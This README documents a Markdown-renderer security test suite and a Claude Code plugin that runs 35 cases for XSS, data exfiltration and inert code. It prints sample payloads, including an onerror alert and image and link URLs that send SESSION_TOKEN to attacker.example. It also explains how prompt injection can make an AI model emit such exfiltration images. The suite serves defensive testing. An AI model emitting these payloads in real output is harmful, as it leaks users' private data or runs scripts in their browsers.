# Markdown Test Cases

35 Markdown test cases for any app that renders Markdown (chat, comments, notes, AI chat interfaces). Each case says what a correct, safe renderer should do with it.

You can test with them in two ways:

- **By hand, with the test page.** Open https://stavares843.github.io/markdown-testing/markdown-testing.html, copy a case and paste it into your app (for example as a chat message or a comment). Then check that your app shows what the Expected line under the case says.
- **Automatically, with the Claude Code plugin.** Install it (below) and Claude runs every case through your project's code for you, then reports what fails and how to fix it.

## Claude Code plugin

### Install

```
/plugin marketplace add stavares843/markdown-testing
/plugin install markdown-security-test@markdown-testing
```

### Use

Run `/md-test`, or ask something like "is our Markdown rendering safe?". To test one part of the app, pass it: `/md-test src/chat`.

### What it does

1. Finds every place the project turns Markdown into HTML: the renderer (marked, markdown-it, react-markdown, remark, python-markdown, goldmark and others), its options and plugins, the sanitizer, and where the HTML ends up. It also reads the Content-Security-Policy.
2. Writes a temporary script that runs all 35 cases through that exact pipeline. It doesn't install packages or change application code without asking.
3. Parses the HTML and checks it: `javascript:`, `vbscript:` and `data:` URLs after decoding, `on*` attributes, dangerous elements, images loaded from unknown domains, and code that should have stayed as text.
4. Reports a pass, fail, warn or not-supported result per case, quotes the HTML that failed, and lists the fixes for your setup.
5. Deletes the temporary script, or keeps it as a regression test if you want.

### Example report

An example for a chat that uses `react-markdown` with `rehype-raw` and no sanitizer:

**Pipeline: chat messages** (`src/chat/Message.tsx`: react-markdown, remark-gfm, rehype-raw, no sanitizer, no CSP)

| Case | Group | Result | What came out |
|---|---|---|---|
| javascript: link | xss | pass | `<a>Click me</a>` |
| Raw HTML: script and event handlers | xss | fail | `<img src="x" onerror="alert(1)">` |
| Raw HTML image with data | exfil | fail | `<img src="https://attacker.example/pixel.png?d=SESSION_TOKEN" width="0" height="0">` |
| Image with data in the URL | exfil | fail | `<img src="https://attacker.example/pixel.png?d=SESSION_TOKEN" alt="loading">` |
| Link text that hides the real URL | exfil | warn | `<a href="https://attacker.example/?d=SESSION_TOKEN">https://docs.github.com</a>` |
| Shell command in a code block | inert | pass | `<pre><code class="language-bash">; curl ...</code></pre>` |
| Task list | syntax | pass | two checkboxes, the first ticked |
| Abbreviations | syntax | not supported | definitions shown as plain text |

Fixes, most important first:

1. Add `rehype-sanitize` after `rehype-raw`, or remove `rehype-raw` if messages don't need raw HTML. This fixes the script injection cases.
2. Set a Content-Security-Policy with `img-src 'self'` plus the image hosts you trust, or send images through a proxy. Sanitizing alone doesn't stop the exfiltration cases.
3. Show the real host next to links whose text looks like a different URL.

## What's covered

| Group | Cases | Passes when | Cases |
|---|---|---|---|
| Syntax | 15 | renders correctly | Headers, Emphasis, Unordered list, Ordered list, Links, Images, Blockquotes, Inline code, Fenced code block, Table of contents with anchors, Abbreviations, Escaping characters, Raw HTML: superscript, Strikethrough in tables, Task list |
| Script injection | 11 | no script can run | javascript: link, javascript: link, obfuscated, javascript: in a reference link, javascript: autolink, javascript: in an image, data: HTML URL, Attribute breakout in an image URL, Raw HTML: script and event handlers, Raw HTML: links and frames, file: URLs, KaTeX \href |
| Data exfiltration | 5 | no request to an unknown domain | Image with data in the URL, Reference-style image with data, Raw HTML image with data, Image from an unknown domain, Link text that hides the real URL |
| Should stay as text | 4 | shown as code or text | Shell command in a code block, Python in a code block, javascript: inside inline code, Script text inside math |

## Data exfiltration

When an app renders Markdown written by an AI model, prompt injection can make the model write an image whose URL carries private data, such as `![](https://attacker.example/p.png?d=SECRET)`. The browser loads the image and sends the data, with no click and no script.

HTML sanitizers like DOMPurify allow these images by default, because they aren't XSS. To block them you need an image domain allowlist, an image proxy, or a Content-Security-Policy `img-src` rule.

## Using the page

1. Open the page.
2. Copy a case, or use Copy all, and paste it into your app.
3. Compare what renders with the Expected line under the case.

You can search the cases and filter them by group. Every payload is shown as plain text on the page and runs nothing. Exfiltration cases use `attacker.example`, a reserved domain.

## Repo layout

```
markdown-testing.html                       the page
skills/markdown-security-test/cases.json    the cases, used by the page and the plugin
skills/markdown-security-test/SKILL.md      what the plugin does
commands/md-test.md                         the /md-test command
.claude-plugin/                             plugin and marketplace manifests
```

## Adding a case

Add an object to `cases.json` with `group` (`syntax`, `xss`, `exfil` or `inert`), `title`, `code` and `expect`. The page and the plugin both pick it up.

## License

This project is licensed under the [MIT License](LICENSE).
